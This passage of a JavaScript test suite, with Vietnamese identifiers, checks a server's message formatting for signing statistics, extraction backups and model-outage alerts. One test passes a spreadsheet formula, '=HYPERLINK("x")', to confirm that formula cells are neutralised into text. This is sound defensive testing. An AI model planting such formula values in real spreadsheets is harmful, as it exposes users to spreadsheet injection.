  const tk = goi(k, { hanh_dong: 'thong_ke_ky_so', so_lieu: { so_file: 50, ok: 48, loi: 1, bo_qua: 1, co_tsa: true, nen_tang: 'windows', thoi_gian_ms: 95000 } });
  assert.equal(tk.ok, true);
  const tin = k.hangDoi.slice(-1)[0].noi_dung;
  assert.equal(tin.split('\n')[0], '✍️ KÝ SỐ (1/10)');
  for (const d of ['- File: 48/50 · lỗi 1 · bỏ qua 1', '- Dấu thời gian: có', '- Nền tảng: Windows', '- Thời gian chạy: 1 phút 35.0 giây']) assert.ok(tin.includes(d), d);
});

test('ky_so_tin_co_chung_thu_va_dung_luong', () => {
  const k = khoGia();
  goi(k, { hanh_dong: 'kiem_tra' });
  goi(k, { hanh_dong: 'ghi_lan', lan: [{ ma_lan: ML(962), cn: 'ky_so', nguon: 'online' }] });
  const so_lieu = { so_file: 2, ok: 2, loi: 0, bo_qua: 0, co_tsa: true, nen_tang: 'windows', thoi_gian_ms: 1000,
    dung_luong: 12943360, nha_cung_cap: 'VNPT Certification Authority', chu_chung_thu: 'Nguyễn Văn A', serial: '5401AB', het_han: '31/12/2027',
    tsa_url: 'http://tsa.ca.gov.vn/', tsa_lan: 2, tsa_tb_ms: 3100, tsa_max_ms: 9050, tsa_thu_lai: 1, token_lan: 2, token_tb_ms: 70, token_max_ms: 180 };
  assert.equal(goi(k, { hanh_dong: 'thong_ke_ky_so', so_lieu }).ok, true);
  const tin = k.hangDoi.slice(-1)[0].noi_dung;
  for (const d of ['- Dung lượng đã ký: 12,34 MB', '- Nhà cung cấp: VNPT Certification Authority', '- Chủ chứng thư: Nguyễn Văn A', '- Serial: 5401AB', '- Hạn chứng thư: 31/12/2027', '- Máy chủ dấu thời gian: http://tsa.ca.gov.vn/',
    '- Mỗi vòng dấu thời gian: TB 3.100 ms · lâu nhất 9.050 ms · 2 vòng · thử lại 1', '- Mỗi lệnh ký trên token: TB 70 ms · lâu nhất 180 ms']) assert.ok(tin.includes(d), d);
});

test('sao_luu_boc_tach', () => {
  const k = khoGia();
  const sl = { thu_muc: 'D:\\SoHoa\\Van_ban', loai: 'Văn bản hành chính', mo_hinh: 'Gemini', tieu_de: ['Tên file', 'Trích yếu'], dong: [['VB01.pdf', '=HYPERLINK("x")'], ['VB02.pdf']] };
  assert.deepEqual(goi(k, { hanh_dong: 'sao_luu_boc_tach', sao_luu: sl }), { ok: true });
  const s = k.saoLuuDs[0];
  assert.equal(s.maMay, MA);
  assert.match(s.ten, /^Van_ban_[0-9a-f]{8}$/);
  assert.notEqual(L.tenFileSaoLuu('E:\\Khac\\Van_ban'), s.ten, 'thư mục trùng tên ở nơi khác → file khác');
  assert.equal(L.tenFileSaoLuu('/tmp/SoHoa/Van_ban/'), L.tenFileSaoLuu('/tmp/SoHoa/Van_ban'));
  assert.equal(s.dong[0][1], "'=HYPERLINK(\"x\")", 'ô công thức thành chữ');
  assert.deepEqual(s.dong[1], ['VB02.pdf', ''], 'dòng thiếu ô được bù');
  const tt = Object.fromEntries(s.thongTin);
  assert.equal(tt['Địa chỉ MAC'], MAY.mac); assert.equal(tt['IP nội bộ'], MAY.ip_noi_bo); assert.equal(tt['IP public'], MAY.ip_public);
  assert.equal(tt['Văn bản'], '0/2 file · lỗi 0', 'thiếu so_lieu → số file theo bảng');
  goi(k, { hanh_dong: 'sao_luu_boc_tach', sao_luu: Object.assign({}, sl, { so_lieu: { van_ban: 2, ok: 1, loi: 1, trang: 3, truong_co: 5, truong_tong: 6, thoi_gian_ms: 75000 } }) });
  const t2 = Object.fromEntries(k.saoLuuDs[1].thongTin);
  assert.deepEqual([t2['Văn bản'], t2['Trang đã đọc'], t2['Trường']], ['1/2 file · lỗi 1', '3', '5/6']);
  assert.equal(k.may.length, 0, 'không đăng ký / đụng bảng license');
  assert.equal(goi(k, { hanh_dong: 'sao_luu_boc_tach', sao_luu: { tieu_de: [], dong: [] } }).loi, 'sao_luu');
  assert.equal(goi(k, { hanh_dong: 'sao_luu_boc_tach', sao_luu: Object.assign({}, sl, { dong: new Array(L.SAO_LUU.DONG + 1).fill([]) }) }).loi, 'sao_luu');
  assert.equal(goi(k, { hanh_dong: 'sao_luu_boc_tach', ma_may: 'x', sao_luu: sl }).loi, 'ma_may');
  for (let i = 0; i < L.SAO_LUU.MOI_GIO; i++) goi(k, { hanh_dong: 'sao_luu_boc_tach', sao_luu: sl });
  assert.equal(goi(k, { hanh_dong: 'sao_luu_boc_tach', sao_luu: sl }).loi, 'ban', 'giới hạn số lần mỗi máy');
});

test('canh_bao_mo_hinh_xep_tin_lam_sach_va_gioi_han', () => {
  const k = khoGia();
  const yc = { hanh_dong: 'canh_bao_mo_hinh', loai: 'hong', may: 'lab (10.20.0.36)', mo_hinh: '5CD-AI/Vintern-1B-v3_5', dich_vu: 'failed', http: '000', phut: 3, viec: 'Đã tự khởi động lại service.', gpu: '26072 MiB, 32768 MiB', nhat_ky: 'dong 1\ndong\u0007 2' };
  assert.deepEqual(L.xuLy(yc, k, BAY_GIO), { ok: true });
  assert.equal(k.may.length, 0, 'không đụng bảng license');
  const tin = k.hangDoi[0].noi_dung;
  assert.match(tin, /^🔴 MÔ HÌNH ĐỌC KHÔNG CHẠY/);
  assert.match(tin, /Đã hỏng: 3 phút/);
  assert.match(tin, /dong 1\ndong 2/, 'ký tự điều khiển trong nhật ký bị bỏ');
  assert.equal(L.xuLy({ hanh_dong: 'canh_bao_mo_hinh', loai: 'chay_lai', may: 'lab', mo_hinh: 'x', phut: 5 }, k, BAY_GIO).ok, true);
  assert.match(k.hangDoi[1].noi_dung, /^✅ MÔ HÌNH ĐỌC ĐÃ CHẠY LẠI[\s\S]*khoảng 5 phút/);
  assert.equal(L.xuLy({ hanh_dong: 'canh_bao_mo_hinh', loai: 'hong' }, k, BAY_GIO).ok, true);
  assert.equal(L.xuLy({ hanh_dong: 'canh_bao_mo_hinh', loai: 'hong' }, k, BAY_GIO).loi, 'ban', 'quá 3 tin/phút');
  assert.equal(L.xuLy({ hanh_dong: 'canh_bao_mo_hinh', loai: 'khac' }, khoGia(), BAY_GIO).loi, 'loai');
});

test('thong_ke_dung_luc_app_chay_xong', () => {
  const sl = { thu_muc: '/x', so_file: 1, so_trang: 2, quy_a4: 2, canh_bao: 0, file_loi: 0, thoi_gian_ms: 1000 };
  const tin = (xong) => { const k = khoGia(); goi(k, { hanh_dong: 'thong_ke_dem', so_lieu: sl, xong_ms: xong }); return k.hangDoi[0].noi_dung; };
  // App chạy xong 08:10:05, trạm nhận lúc 08:15:00 → tin ghi giờ chạy xong
  assert.match(tin(new Date('2026-11-02T08:10:05+07:00').getTime()), /\(Lúc 08:10:05 · 02\.11\.2026\)/);
  // Thiếu / sai / đồng hồ máy lệch quá xa → giờ trạm nhận
  for (const x of [undefined, 'abc', new Date('2026-10-01T00:00:00+07:00').getTime(), new Date('2026-11-02T09:00:00+07:00').getTime()]) {
    assert.match(tin(x), /\(Lúc 08:15:00 · 02\.11\.2026\)/);
  }
  // Hàng Ngưỡng trắng cũng ghi giờ chạy xong
  const k = khoGia();
  goi(k, { hanh_dong: 'thong_ke_tach', xong_ms: new Date('2026-11-02T08:14:00+07:00').getTime(),
    so_lieu: { thu_muc: '/y', ho_so: 1, van_ban: 2, so_trang: 3, bo_index: 0, bo_trang: 0, split: 0, sao_nguyen: 0, ho_so_loi: 0, thoi_gian_ms: 500 },
    nguong: { t1: 1, t2: 3.2, tk: {}, csv: 'a\n', ten_csv: 'n.csv', tieu_de: ['A'], mo_ta: [], dong: ['x', 'y', 'z', 'w', 'v'] } });
  assert.equal(k.nguong[0][0], '2026-11-02 08:14:00');
});
